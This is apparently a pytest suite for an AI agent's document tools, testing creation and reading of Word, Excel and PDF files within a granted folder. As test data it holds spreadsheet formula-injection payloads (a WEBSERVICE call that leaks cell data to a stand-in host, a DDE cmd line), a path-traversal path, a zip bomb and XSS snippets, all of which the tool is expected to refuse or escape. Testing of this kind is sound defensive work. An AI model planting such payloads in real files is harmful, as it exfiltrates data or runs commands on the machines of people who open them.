"""D140: create and read .docx, .xlsx and .pdf inside the granted folder."""

import io
import zipfile

import pytest

from zoro.tools.base import ToolCall, ToolError
from zoro.tools.documents import formats
from zoro.tools.documents.tools import register_document_tools
from zoro.tools.registry import ToolRegistry
from zoro.tools.workspace.capability import WorkspaceCapability
from zoro.tools.workspace.write_capability import WorkspaceWriteCapability

TEXT = """# Tea report

Steep for **four** minutes & enjoy.

- green
- नमस्ते

| Tea | Price |
| --- | --- |
| Assam | 120 |
"""
SHEETS = [{"name": "Prices", "rows": [["Tea", "Price"], ["Assam", 120], ["Total", "=SUM(B2:B2)"]]}]


@pytest.fixture
async def tools(tmp_path):
    async with (
        await WorkspaceCapability.open(tmp_path) as reader,
        await WorkspaceWriteCapability.open(tmp_path) as writer,
    ):
        registry = ToolRegistry()
        register_document_tools(registry, reader, writer)

        async def call(name, **arguments):
            prepared = registry.prepare(ToolCall(name=name, arguments=arguments))
            return prepared, await prepared.execute()

        yield call


async def test_a_word_file_round_trips_with_its_table(tools, tmp_path):
    prepared, made = await tools("documents.create", path="tea.docx", text=TEXT)
    assert dict(prepared.approval_display.fields)["Path"] == "tea.docx"
    assert made.size_bytes == (tmp_path / "tea.docx").stat().st_size
    _, read = await tools("documents.read", path="tea.docx")
    assert "Tea report" in read.text and "four minutes & enjoy" in read.text
    assert "नमस्ते" in read.text and "Assam | 120" in read.text
    assert read.next_offset is None and read.untrusted


async def test_a_workbook_keeps_numbers_and_safe_formulas(tools):
    await tools("documents.create", path="p.xlsx", sheets=SHEETS)
    _, read = await tools("documents.read", path="p.xlsx")
    assert "[Prices]" in read.text and "Assam | 120" in read.text
    assert "=SUM(B2:B2)" in read.text  # Nobody has calculated it yet; say what is there.


@pytest.mark.parametrize(
    "cell",
    [
        '=WEBSERVICE("http://x.example/?"&A1)',
        '=HYPERLINK("http://x.example","a")',
        "=cmd|' /C calc'!A0",
        "='[other.xlsx]S'!A1",
        "@SUM(A1)",
    ],
)
async def test_a_formula_that_reaches_outside_is_refused(tools, cell, tmp_path):
    with pytest.raises(ToolError) as refused:
        await tools("documents.create", path="x.xlsx", sheets=[{"name": "S", "rows": [[cell]]}])
    assert refused.value.code == "unsafe_formula" and not (tmp_path / "x.xlsx").exists()


async def test_nothing_is_replaced_and_bad_requests_are_refused(tools, tmp_path):
    (tmp_path / "old.docx").write_bytes(b"mine")
    with pytest.raises(ToolError):
        await tools("documents.create", path="old.docx", text="x")
    assert (tmp_path / "old.docx").read_bytes() == b"mine"
    for bad in (
        {"path": "a.exe", "text": "x"},
        {"path": "a.docx"},
        {"path": "a.xlsx", "text": "x"},
        {"path": "../a.docx", "text": "x"},
    ):
        with pytest.raises(ToolError):
            await tools("documents.create", **bad)
    with pytest.raises(ToolError) as broken:
        await tools("documents.read", path="old.docx")
    assert broken.value.code == "document_unreadable"


def test_a_zip_bomb_is_refused_before_it_is_unpacked():
    packed = io.BytesIO()
    with zipfile.ZipFile(packed, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("word/document.xml", b"0" * (formats.MAX_UNPACKED_BYTES + 1))
    with pytest.raises(ToolError) as refused:
        formats.read("a.docx", packed.getvalue())
    assert refused.value.code == "document_too_large"


async def test_long_text_is_read_in_parts(tools):
    await tools(
        "documents.create", path="long.docx", text="\n\n".join(f"Line {n}" for n in range(1500))
    )
    _, first = await tools("documents.read", path="long.docx")
    _, second = await tools("documents.read", path="long.docx", offset=first.next_offset)
    whole = "\n".join(f"Line {n}" for n in range(1500))
    assert first.text + second.text == whole[: len(first.text + second.text)]


def test_markup_in_text_is_shown_not_run():
    page = formats.to_html("# <script>alert(1)</script>\n\n<img src=x onerror=alert(1)>")
    assert "<script" not in page and "<img" not in page and "&lt;script&gt;" in page


@pytest.mark.browser
async def test_a_pdf_round_trips(tools, tmp_path):
    await tools("documents.create", path="tea.pdf", text=TEXT)
    assert (tmp_path / "tea.pdf").read_bytes().startswith(b"%PDF-")
    _, read = await tools("documents.read", path="tea.pdf")
    assert "Tea report" in read.text and "Assam" in read.text and "[Page 1]" in read.text
